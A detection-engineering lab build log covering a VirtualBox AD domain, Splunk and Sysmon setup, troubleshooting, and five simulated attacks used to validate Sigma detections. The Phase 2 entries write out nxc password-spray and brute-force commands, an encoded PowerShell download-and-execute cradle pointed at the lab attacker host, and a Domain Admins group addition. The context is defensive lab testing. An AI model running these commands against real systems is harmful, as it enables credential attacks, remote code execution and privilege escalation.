# Build log

A running journal of how this lab got built: what I did, why, what broke, and how I fixed it. Newest entries go at the bottom.

**Screenshots** live in [`evidence/screenshots/`](../evidence/screenshots/), named `P<phase>-<step>-<what>.png` (for example `P1-03-splunk-first-login.png`). Screenshots of the VM screens are taken host-side with `VBoxManage controlvm <vm> screenshotpng`, which captures the VM's real display with no desktop or cropping.

---

## Phase 0 — Detection-as-code pipeline (2026-09-30)

- Set up the repo layout, a [required-fields schema](../detections/schema.json), and a [validator](../scripts/validate_rules.py) every rule has to pass.
- Wrote the first Sigma rule: [encoded PowerShell](../detections/sigma/powershell_encoded_command.yml) (MITRE T1059.001).
- Built the [GitHub Actions pipeline](../.github/workflows/detections-ci.yml): lint → schema check → compile Sigma to Splunk SPL on every push.
- **Result:** green CI run. The detection side was built before any VMs existed, so the lab plugs into a pipeline that already works.

---

## Phase 1 — Lab build + log flow

**Goal:** a real logon event from `WM-WS01` shows up in Splunk.

### Step 1 — Lab-as-code VM build (2026-10-07)

**What:** wrote [`New-WengerLab.ps1`](../scripts/lab/New-WengerLab.ps1), which creates every VM from code, and [`Set-LabInternet.ps1`](../scripts/lab/Set-LabInternet.ps1), the air-gap switch. Ran it: `WM-SIEM` (Ubuntu Server, 4 GB, 80 GB disk) and `WM-WS01` (Windows 10, 3 GB, 50 GB disk) got created. `WM-DC01` was skipped automatically because the Server 2022 ISO wasn't downloaded yet. Re-running the script later builds just that one.

**Why:**
- **Reproducible.** Anyone (or future me) can rebuild the identical lab from one script.
- **Isolated by design.** Each VM gets one NIC on the internal `WengerLAN` network and one NAT NIC that only exists for downloads. That NIC gets unplugged before attacks.
- **Locked-down management.** Splunk Web and SSH are forwarded to `127.0.0.1` only, so nothing on my home network can reach them.
- **Disk placement.** VMs live on `D:\VMs\WengerMotors`. `C:` only had 16 GB free, and a full host disk mid-install can corrupt a VM.

**Design doc:** [`architecture/network-design.md`](../architecture/network-design.md)

### Troubleshooting — VMs crawling because Hyper-V owned the CPU (2026-10-07)

**Symptom:** the Ubuntu installer on `WM-SIEM` hung at "Loading essential drivers" for 3+ minutes, then dumped kernel call traces (CPU-stall warnings).

**Diagnosis:** read the VM's `VBox.log`:
```
HM: HMR3Init: Attempting fall back to NEM: AMD-V is not available
```
Windows' **Virtual Machine Platform** feature had the Windows hypervisor running, which takes exclusive control of the CPU's virtualization extensions (AMD-V). VirtualBox was forced into its slow fallback mode (NEM, running through the Hyper-V API). `Win32_ComputerSystem.HypervisorPresent` was `True` and virtualization-based security was running.

**Fix:** turned off Virtual Machine Platform, ran `bcdedit /set hypervisorlaunchtype off`, rebooted.

**Verified:**
```
HM: HMR3Init: AMD-V w/ nested paging
HM: Using AMD-V implementation 2.0
```
`HypervisorPresent` = `False`. VMs now get full hardware virtualization.

**Tradeoff, noted on purpose:** this disables Windows' virtualization-based security layer on the host (and WSL2/Docker/Sandbox, which I don't use). Reversible with `bcdedit /set hypervisorlaunchtype auto`. Acceptable for a dedicated lab host.

### Step 2 — Ubuntu Server on WM-SIEM (2026-10-07)

**What:** installed Ubuntu Server 26.04 on `WM-SIEM`.
- `enp0s3` (lab, WengerLAN): **static `10.10.10.30/24`**, no gateway, no DNS. "Autoconfiguration failed" in the installer was expected, because WengerLAN has no DHCP server on purpose.
- `enp0s8` (NAT): DHCP `10.0.3.15`, build-time internet only.
- Whole disk, no LVM (the Ubuntu installer's LVM default only uses about half the disk, and Splunk indexes need the room).
- OpenSSH installed. Managed over SSH from the host (`ssh -p 2222 zachw@127.0.0.1`) instead of the VirtualBox console.
- Checked the server's ED25519 host-key fingerprint on first SSH connect against the one printed on the VM console at first boot.
- `apt full-upgrade`, time zone set to `America/Los_Angeles`, ISO ejected, VM snapshot `siem-base`.

**Why static IP:** every forwarder in the lab sends logs to `10.10.10.30:9997`. If that address could change, log collection would silently break.

**Why the time zone matters:** Splunk lines events up by timestamp. A wrong clock or zone means a wrong attack timeline.

![SIEM network config](../evidence/screenshots/P1-02-siem-network.png)
![IP check over SSH](../evidence/screenshots/P1-02-siem-ip-check.png)

**Snag — PC slept mid-snapshot:** the first snapshot was taken live (VM running), and the host PC went to sleep partway through. `VBox.log` showed `Pausing VM execution, reason 'HostSuspend'`, then `SSM: Giving up: Too many passes!`. That left the VM wedged: VirtualBox's manager reported "Running" while the VM engine was actually suspended, so pause, resume, and snapshot all failed with `VERR_VM_INVALID_VM_STATE`. Fixed by forcing the VM off, booting it to confirm it was healthy (SSH back in 15 s), shutting it down cleanly, and taking the snapshot **while powered off**. Lesson: snapshot lab VMs powered off, and don't let the host sleep while the lab is running.

### Step 3 — Splunk Enterprise on WM-SIEM (2026-10-13)

**What:** installed Splunk Enterprise 10.6 from the `.deb`, then configured it **as code**: indexes and the receiving port live in a small Splunk app in this repo ([`configs/splunk/apps/wm_siem_base`](../configs/splunk/apps/wm_siem_base)), not clicked together in the UI.

| Setting | Value | Why |
|---|---|---|
| Runs as | `splunk` service account, not root | If Splunk is ever compromised, the attacker gets one unprivileged account, not the server |
| `splunk` account | password locked, shell `/usr/sbin/nologin` | Matches the [access model](../architecture/access-model.md): service accounts can't log in interactively |
| Startup | systemd unit `Splunkd`, enabled on boot | Comes back on its own after a reboot |
| Indexes | `wineventlog`, `sysmon` (90-day retention, 10 GB cap each) | One index per source, so retention and access can be split per source. `ai_agent` stays reserved, not created |
| Receiving | `splunktcp://9997` | Where the Universal Forwarders on DC01 and WS01 will send logs |
| Splunk Web | `127.0.0.1:8000` on the host, through the localhost-only NAT forward | Not reachable from anything else on my network |

**Verified on the box:**
```
== splunkd runs as:        splunk
== listening:              0.0.0.0:8000  0.0.0.0:8089  0.0.0.0:9997
== splunk account:         L (locked)  /usr/sbin/nologin
== indexes on disk:        sysmon  wineventlog
== systemd:                active, enabled
```

![Splunk first login](../evidence/screenshots/P1-03-splunk-first-login.png)

The two lab indexes, created by the `wm_siem_base` app (see the App column) with the 10 GB cap from `indexes.conf`:

![Splunk indexes](../evidence/screenshots/P1-03-splunk-indexes.png)

**Snapshot:** `splunk-installed` (taken powered off). After the reboot, Splunk Web came back on its own in about 100 seconds, which confirms the systemd boot-start works.

**Snag:** the first web login failed. Turned out to be a typo in the admin password at the setup prompt (hidden input), not a broken install. Recovery plan was ready (`user-seed.conf`, Splunk's official way to reset the first admin) but wasn't needed.

### Step 4 — WM-DC01 becomes the domain controller (2026-10-13)

**What:** installed Windows Server 2022 Standard (Desktop Experience), added VirtualBox Guest Additions, then configured and promoted it **from scripts**, run into the VM from the host with `VBoxManage guestcontrol`:
- [`01-Set-DCNetwork.ps1`](../scripts/lab/dc01/01-Set-DCNetwork.ps1): adapters matched by MAC and renamed `WengerLAN` / `Internet-NAT`, static `10.10.10.10/24`, DNS pointed at itself on both adapters, NAT address kept out of the domain's DNS, Pacific time, hostname `WM-DC01`.
- [`02-Install-WengerDomain.ps1`](../scripts/lab/dc01/02-Install-WengerDomain.ps1): installed AD DS + DNS and promoted it to the first DC of a new forest, `wengermotors.local` (NetBIOS `WENGERMOTORS`). The restore-mode password is passed in at run time, never stored in the repo.

**Verified after the reboot:**
```
Host:     WM-DC01
Domain:   wengermotors.local
DC:       WM-DC01.wengermotors.local
Services: NTDS Running · DNS Running · KDC Running · Netlogon Running
```
The promotion printed two expected warnings for an isolated lab: no DNS delegation from a parent zone (there isn't one), and the NAT adapter still uses DHCP.

**Snapshot:** `dc-base` (before promotion, taken powered off).

### Step 5a — Wenger Motors org in Active Directory (2026-10-17)

**What:** [`03-New-WengerOrg.ps1`](../scripts/lab/dc01/03-New-WengerOrg.ps1), run into DC01 from the host, built the company:
- **OUs:** `WengerMotors` → Executive, Engineering, Sales, IT, Contractors, ServiceAccounts, Workstations
- **Groups:** `GG-Executive`, `GG-Engineering`, `GG-Sales`, `GG-IT`, `GG-Helpdesk`, `GG-Contractors`. Access is granted to groups, never to individuals.
- **9 employees** with titles and departments (CEO, CFO, chief engineer, senior engineer, IT admin, sales rep, helpdesk, security intern, external contractor)
- **2 service accounts** (`svc-backup`, `svc-deploy`) in their own OU, flagged non-interactive by design
- Safe to re-run. The password is passed in at run time, not stored in the repo.

![Wenger Motors OUs in AD](../evidence/screenshots/P1-05-aduc-wengermotors.png)

### Step 6a — WM-WS01 joins the domain (2026-10-19)

**What:** [`ws01/01-Join-WengerDomain.ps1`](../scripts/lab/ws01/01-Join-WengerDomain.ps1) confirms the edition can join a domain (Windows 10 **Pro**), matches adapters by MAC (`WengerLAN` / `Internet-NAT`), sets static `10.10.10.20` with DNS pointed at the DC, checks the DC actually answers DNS and LDAP (389), then joins `wengermotors.local` with the computer account placed straight into `OU=Workstations,OU=WengerMotors`.

**Verified from the DC:**
```
WM-DC01   CN=WM-DC01,OU=Domain Controllers,DC=wengermotors,DC=local
WM-WS01   CN=WM-WS01,OU=Workstations,OU=WengerMotors,DC=wengermotors,DC=local
```

**Snags (three, all fixed):**
1. **UAC blocked the automation.** Running the script into the VM as the local admin `wmuser` failed with "Access is denied." Windows strips admin rights from remote-style logons by *local* accounts (UAC remote restrictions). I didn't turn that protection off. I ran the one admin step myself in an elevated PowerShell, and used a **domain** admin account for everything after the join. Domain accounts aren't filtered the same way.
2. **Ping was the wrong health check.** `Test-Connection` to the DC failed with "Generic failure" right after the IP changed, and the DC's firewall drops ICMP anyway. Replaced it with what a join actually needs: DNS resolution of the domain plus TCP 389 (LDAP), retried for up to 60 seconds.
3. **Join + rename in one call half-failed.** `Add-Computer -NewName` joined the domain, but the rename failed with "The directory service is busy." Fixed by rebooting and renaming separately as the domain admin. The script now renames first and joins on a second pass, so a rebuild avoids this.

### Step 6b — Sysmon + Universal Forwarder on WM-WS01 (2026-10-19)

**What:** [`windows/Install-WengerTelemetry.ps1`](../scripts/lab/windows/Install-WengerTelemetry.ps1) installs Sysmon (SwiftOnSecurity config) and the Splunk Universal Forwarder, then deploys two forwarder apps from this repo:
- [`wm_windows_inputs`](../configs/splunk/forwarder/apps/wm_windows_inputs/local/inputs.conf): Security, System, Application, PowerShell/Operational → `wineventlog`. Sysmon/Operational (as XML) → `sysmon`. The noisy Windows Filtering Platform events (5156-5158) are dropped.
- [`wm_forwarder_outputs`](../configs/splunk/forwarder/apps/wm_forwarder_outputs/local/outputs.conf): send everything to `10.10.10.30:9997`.

**Supply chain check before installing:** verified the Authenticode signatures on the host first. `Sysmon64.exe` is signed by Microsoft Windows Publisher, and the forwarder `.msi` by Splunk LLC, both `Valid`. The Sysmon config is plain XML, so its SHA-256 got recorded instead.

**Least privilege:** the forwarder runs as the virtual account `NT SERVICE\SplunkForwarder`, not LocalSystem, and its own local admin gets a random password (`GENRANDOMPASSWORD=1`) that nobody knows or stores.

**Snag, access denied on Sysmon:** Windows logs flowed right away, but the `sysmon` index stayed empty. The forwarder's `splunkd.log` said:
```
unable to subscribe to Windows Event Log channel 'Microsoft-Windows-Sysmon/Operational': errorCode=5
```
Error 5 = access denied. The Sysmon channel's ACL only allows SYSTEM, Administrators, and **Event Log Readers** (`S-1-5-32-573`). The fix that keeps least privilege: add `NT SERVICE\SplunkForwarder` to Event Log Readers (read-only log access) instead of running the forwarder as SYSTEM. After a restart the `sysmon` index went from 16 KB to 348 KB.

**Verified on WM-SIEM:** one forwarder connection established from `10.10.10.20` on 9997, and both indexes growing.

### Step 7 — Proof: a domain login shows up in Splunk (2026-10-19) ✅ Phase 1 goal

Logged into WM-WS01 as the domain user `WENGERMOTORS\intern.summer`, then searched:
```
index=wineventlog host=WM-WS01 EventCode=4624 Account_Name=intern.summer
| table _time host Account_Name Logon_Type Source_Network_Address
```
One event: `intern.summer` on `WM-WS01`, **Logon_Type 2** (interactive, at the keyboard). `Account_Name` shows two values because 4624 records both the account that *requested* the logon (the machine, `WM-WS01$`) and the account that *logged on* (`intern.summer`).

![First domain logon in Splunk](../evidence/screenshots/P1-07-first-logon-in-splunk.png)

**Still open before calling Phase 1 fully complete:**
- Forwarder + Sysmon on **WM-DC01** (a DC has no local Event Log Readers group, so its least-privilege setup is different)
- Advanced audit policy GPO (Step 5b)
- Splunk Add-ons for Windows + Sysmon on WM-SIEM, for clean field parsing of the XML Sysmon events

## Restart 2026-12-17: health check after 2 months idle
**What:** Booted the lab cold. Splunk trial license had expired (60 days from 2026-10-12). Switched Splunk to the Free license group so search works again. Booted DC01 and checked NTDS, DNS, Kdc, Netlogon, W32Time (all running), `dcdiag /q` clean, 14 AD users. Booted WS01: forwarder + Sysmon running, port 9997 reachable, 193 sysmon + 516 wineventlog events searchable.
**What broke:** (1) `wm_ssh.py` refused to connect, WM-SIEM's SSH host key had changed. Reset the known_hosts entries after confirming only that VM was running behind the port forward. (2) Expired license blocks ALL searching, not just alerts ("litsearch" error) until you move to Free or load a new license.
**Fix:** `splunk edit licenser-groups Free -is_active 1` + restart. Scripts: `scripts/lab/dc01/Check-DCHealth.ps1`, `scripts/lab/Check-ForwarderHealth.ps1`.
**Still open:** a real license (Developer) so scheduled alerts work for Phase 2.

## Phase 1 wrap-up #1: DC01 telemetry (2026-12-17)
**What:** Sysmon (SwiftOnSecurity config) + Splunk Universal Forwarder on WM-DC01, same apps as WS01. Within minutes Splunk had DC01 Security, System, Application, PowerShell and Sysmon events.
**Why DC is different:** a DC has no local Event Log Readers group, and a virtual service account can't join a domain group. So `Install-WengerTelemetry.ps1` now grants the forwarder's service SID read-only (0x1) on each channel's security descriptor with `wevtutil sl /ca`.
**What broke:** the MSI installs the forwarder as **LocalSystem** on a DC (virtual accounts aren't the default there). That's far more privilege than a log shipper needs. `dc01/Set-ForwarderLeastPriv.ps1` switches it to `NT SERVICE\SplunkForwarder` and grants it its own install dir. Verified after the switch: all channels still flowing.
**Noise to ignore:** `lookup_handler.py not found` errors in the forwarder's splunkd.log are normal on a UF.

## Phase 1 wrap-up #2: audit policy GPO, step 5b (2026-12-17)
**What:** `scripts/lab/dc01/04-New-WengerAuditPolicy.ps1` builds GPO `WM-Audit-Policy` linked at the domain root. It turns on advanced audit subcategories (credential validation, Kerberos AS + service tickets, logon/logoff, account lockout, user/computer/group management, directory changes, process creation, scheduled tasks, policy change), the 4688 command-line field, and PowerShell script block logging (4104).
**How:** advanced audit settings aren't registry values. They live in `audit.csv` in the GPO's SYSVOL folder, so the script writes that file, sets `SCENoApplyLegacyAuditPolicy=1` in `GptTmpl.inf`, then sets the GPO's extension GUIDs + version in AD so clients actually pick it up.
**What broke:** first run built the GPO but never linked it (a `-not (...) | Where` precedence bug in the link check), so nothing applied. Spotted because `auditpol` still showed "Process Creation: No Auditing". Fixed the condition, re-ran, `auditpol` then showed Success + Failure everywhere.
**Proof:** ran `cmd /c echo wm-audit-marker-5b` on WS01, found it in Splunk as `EventCode=4688` with the full command line and parent process (`index=wineventlog EventCode=4688`). That's the field the encoded-PowerShell detection needs.

## Phase 1 closed (2026-12-17)
Clean shutdown of all three VMs from inside (Windows `shutdown /s`, Splunk stopped before `shutdown -h`), then **offline snapshots named `phase1-complete`** on WM-DC01, WM-WS01 and WM-SIEM. Offline on purpose: live snapshots failed before on WM-SIEM and a clean power-off is the reliable way.
State captured: AD domain + 14 accounts, Splunk 10.6 (Free license), Sysmon + forwarder on both Windows boxes, audit GPO, 4688 with command line proven in Splunk.
**Deliberately skipped:** the Splunk Add-ons for Windows and Sysmon. Fields like `Process_Command_Line` already extract fine without them, and they need a Splunkbase login. Revisit if Phase 2 searches need CIM field names.
**Waiting on:** Splunk Developer license (requested 2026-12-17, 3-5 business days). Needed for scheduled alerts.

## Phase 2, detection 1: password spray against AD (2026-12-17)
**What:** cloned the lab's Kali VM to `WM-KALI` (10.10.10.66) on the isolated WengerLAN, left the original untouched. Pulled the 11 real enabled Wenger Motors usernames from AD, ran `nxc smb 10.10.10.10 -u users.txt -p 'Summer2026!' -d wengermotors.local --continue-on-success`. All 11 failed (expected, password isn't valid for anyone) and landed in Splunk as 11 EventCode=4625 events (Logon Type 3, NTLM) from 10.10.10.66, all within ~20 seconds.
**Sigma rule:** [`password_spray_smb.yml`](../detections/sigma/password_spray_smb.yml), T1110.003. Logsource is `authentication`/windows/security, not process_creation, so it needs the `splunk_windows` pySigma pipeline, not `sysmon`.
**What broke:** first wrote the rule with the old Sigma pipe-aggregation syntax (`condition: selection | count(...) by ... > N`) — pySigma rejected it, that syntax is deprecated in favor of Sigma Correlation rules. Fixed by keeping the Sigma rule as a single-event match and adding the distinct-account threshold as a `stats`/`where` wrapper on top of the converted SPL, which is also just how real detection teams split "what matched" (Sigma) from "how many is too many" (the SIEM search). Also found and fixed a real CI bug while doing this: `detections-ci.yml` hardcoded the sysmon pipeline for every rule, which would have broken converting this one. CI now reads each rule's own `logsource.category` and picks `splunk_windows` vs `sysmon`.
**Shipped as config:** `configs/splunk/apps/wm_siem_detections/local/savedsearches.conf`, same config-as-code pattern as the base app. It's a real scheduled search (`cron_schedule = */5 * * * *`, `enableSched = 1`), so once the Developer license lands it becomes a live alert with no further work.
**Evidence:** full 5-part chain in `evidence/password_spray_smb/` — rule, attack doc, raw log sample, a real screenshot of the alert query firing in Splunk Web (11 events, 10.10.10.66, all 11 accounts), and a written disposition.
**Found a real data quirk:** the aggregated search reported `distinct_accounts=12` against only 11 attempts — Splunk's `dc()` counted a null/empty Account_Name as its own value. Documented it in the disposition instead of massaging the numbers to look clean.

## Phase 2, detection 2: brute force ending in lockout (2026-12-17)
**What:** checked the domain's password policy before attacking anything (`Check-LockoutPolicy.ps1`) and found lockout was off entirely (threshold 0) — a real gap, not a lab artifact. Set a real policy (`05-Set-LockoutPolicy.ps1`): 5 bad attempts / 30 min locks the account 30 min. Then ran `nxc smb 10.10.10.10 -u contractor.acme -p passwords.txt -d wengermotors.local`: 4 real bad guesses, account locked on the 5th, last 2 bounced off the lockout. Splunk caught both sides: 8 EventCode=4625 (one earlier stray from detection 1's spray + 7 from this run) and 1 EventCode=4740, both for `contractor.acme`, both from 10.10.10.66.
**Sigma rule:** [`brute_force_lockout.yml`](../detections/sigma/brute_force_lockout.yml), T1110.001. Matches the single 4740 event; the "was it actually preceded by a burst" logic lives in the SPL, same split as detection 1.
**Three real bugs fixed building the correlation SPL** (this took the longest of anything in Phase 2 so far, and all three are good interview material):
1. `Account_Name` on a 4740 event is **multivalued** — it holds both the Subject (the DC's own machine account) and the account that actually got locked out. Fixed with `mvindex(Account_Name, -1)` to grab the right one.
2. First version used `join type=left locked_account [...]`. Since the target account had two separate time buckets of failed logons (an older isolated one, then the real burst), `join`'s "first match" picked the *wrong* bucket — technically ran, silently wrong data. Switched to `map`, which runs a fresh subsearch per lockout event and can bound the window to that lockout's own 30-minute lookback instead of matching on account name alone.
3. `earliest=$lockout_time$-1800` **is not valid** — Splunk's earliest/latest time modifiers don't evaluate arithmetic inline, they need a plain number or a relative spec. Fixed by `eval`-ing `win_start`/`win_end` as real numbers *before* the `map`, then substituting those.
4. Smaller: a boundary bug where `latest=$lockout_time$` (exact second) cut off events that landed in the very same second as the lockout, due to subsecond truncation. Widened to `+5` seconds.
**Found via:** debugging by hand, step by step, against the real Splunk box — ran the base search, then the join, then the map, checking actual output at each stage instead of trusting the syntax. Also found and fixed a quoting bug in my own SSH automation: wrapping the query in double quotes in the local shell let bash silently eat the `$locked_account$` map syntax before it ever reached the remote machine, producing an empty-but-no-error result. Switched to single-quoting the whole remote command.
**Shipped as config:** `configs/splunk/apps/wm_siem_detections/local/savedsearches.conf`, `WM-Detect-BruteForceLockout`, same scheduled-search pattern as detection 1.
**Evidence:** full 5-part chain in `evidence/brute_force_lockout/`.
**Infra note:** SFTP to WM-SIEM started intermittently failing with ENOENT on an otherwise-valid path (worked, then didn't, no pattern found). Worked around by pushing file content as base64 through the normal SSH exec channel instead — that channel never failed once all session.

## Phase 2, detection 3: encoded PowerShell execution (2026-12-17)
**What:** base64-encoded `IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.66:8080/stage2.ps1')` run on WS01 as `powershell.exe -NoProfile -EncodedCommand <b64>`. Download failed (nothing listening on Kali) - fine, the launch itself is what's detected. The Sigma rule for this already existed from Phase 0; this was its first real evidence run.
**Found a real infrastructure gap:** `index=sysmon` events were landing as completely unparsed raw XML - zero fields (`EventID`, `Image`, `CommandLine`, nothing). Phase 1 skipped the Splunk Add-on for Sysmon, reasoning the Windows Security log's fields worked fine without any add-on. That reasoning didn't carry over: Sysmon uses sourcetype `XmlWinEventLog:Microsoft-Windows-Sysmon/Operational`, a raw-XML rendering Splunk's built-in parser doesn't touch (unlike the plain `WinEventLog:Security` sourcetype, which gets generic field extraction natively).
**Fixed with config, not a Splunkbase install:** `configs/splunk/apps/wm_siem_base/local/props.conf`, one `EXTRACT-` regex per field (`EventID`, `Image`, `CommandLine`, `ParentImage`, `ParentCommandLine`, `User`, plus a few for later detections: `TargetObject`, `DestinationIp/Port`, `QueryName/Results`). Verified the regex against the raw XML with `rex` before deploying it as config.
**A second, sneakier bug:** deployed, `btool` confirmed it loaded, and it still didn't work - every field came back empty on a real search. Isolated it by testing the exact same regex on the already-working Security log (`EXTRACT-test_field = LogName=(?<zzz_test>\w+)`) - also empty, by default. Explicitly forcing `-app wm_siem_base` on the CLI search made it work instantly, which pointed at the real cause: a custom app's config isn't automatically visible to every search unless the app is marked global. Fixed with one file, `configs/splunk/apps/wm_siem_base/metadata/local.meta` (`export = system`), same fix applied to `wm_siem_detections`. No code change needed once the actual bug was found - the regex had been correct the entire time.
**Shipped as config:** `configs/splunk/apps/wm_siem_detections/local/savedsearches.conf`, `WM-Detect-EncodedPowerShell`.
**Evidence:** full 5-part chain in `evidence/powershell_encoded_command/`.
**Lesson for future Sysmon-based detections (4, 5, Phase 3):** the field-extraction fix is already shipped and global, so any new Sysmon-based Sigma rule should "just work" against real data from here on - add new `EXTRACT-` lines to the same props.conf only if a rule needs a field not already covered.

## Phase 2, detection 4: new privileged group member (2026-12-17)
**What:** added `intern.summer` (a Summer Intern account) straight to Domain Admins, via `Add-ADGroupMember -Identity "Domain Admins" -Members "intern.summer"` run on DC01. Simulates privilege escalation after an earlier foothold.
**Why this account:** picking the most obviously-wrong account for this group makes the detection's logic impossible to argue with in a writeup - there is no legitimate reason a summer intern needs Domain Admins, so a single hit is the whole incident, no threshold or burst needed.
**Detection:** `detections/sigma/new_privileged_group_member.yml`, matches 4728 (global group) / 4732 (local group) against the privileged group names (Domain Admins, Enterprise Admins, Schema Admins, Administrators). Converts clean with `-p splunk_windows`. No infrastructure bugs this time - plain Windows Security event fields extract natively, same as detections 1 and 2, confirming the Sysmon gap from detection 3 was specific to Sysmon's XML rendering and not a lab-wide logging problem.
**Shipped as config:** `configs/splunk/apps/wm_siem_detections/local/savedsearches.conf`, `WM-Detect-NewPrivilegedGroupMember`.
**Evidence:** full 5-part chain in `evidence/new_privileged_group_member/`.
**4 of 5 detections done.** One left: disabled/stale account logon (T1078), then flip the repo public.

## Phase 2, detection 5: stale service account interactive logon (2026-12-17)
**What:** `svc-backup` (a backup-job service account) logged on interactively from WS01 - a `whoami` as that account, nothing fancier needed. T1078.
**The pivot (the real story here):** original plan was a disabled account (`t.brooks`, simulating an offboarded employee) attempting a logon, expecting a 4625 with the disabled-account sub-status (0xC0000072). Running it from DC01 produced the right client-side Windows error ("account is currently disabled") but generated **zero** Security log events - the disabled check seems to resolve locally before any auth packet goes out. Re-ran from WS01 instead (forcing a real network round trip, same fix pattern as this session's earlier debugging) - still no event for that account. Didn't fully root-cause it in the time available, documented honestly instead of faking a result.
**Pivoted to a stronger, more realistic T1078 expression:** a *valid, enabled* account being used somewhere it never should be, instead of a disabled one failing to authenticate. `svc-backup` producing a Logon_Type=2 (interactive) session is itself the whole signal - no threshold needed, same reasoning as detection 4.
**Detection:** `detections/sigma/stale_service_account_interactive_logon.yml`, EventCode 4624 + Logon_Type IN (2,10) + Account_Name IN (svc-backup, svc-deploy). Converts clean with `-p splunk_windows`. Plain Security-log event, no Sysmon field-extraction issues.
**Shipped as config:** `configs/splunk/apps/wm_siem_detections/local/savedsearches.conf`, `WM-Detect-StaleServiceAccountInteractiveLogon`.
**Evidence:** full 5-part chain in `evidence/stale_service_account_interactive_logon/`.
**Phase 2 done — 5 of 5 detections shipped with full evidence.** Open item for later: why the disabled-account 4625 never generated, worth a real dig in Phase 3.
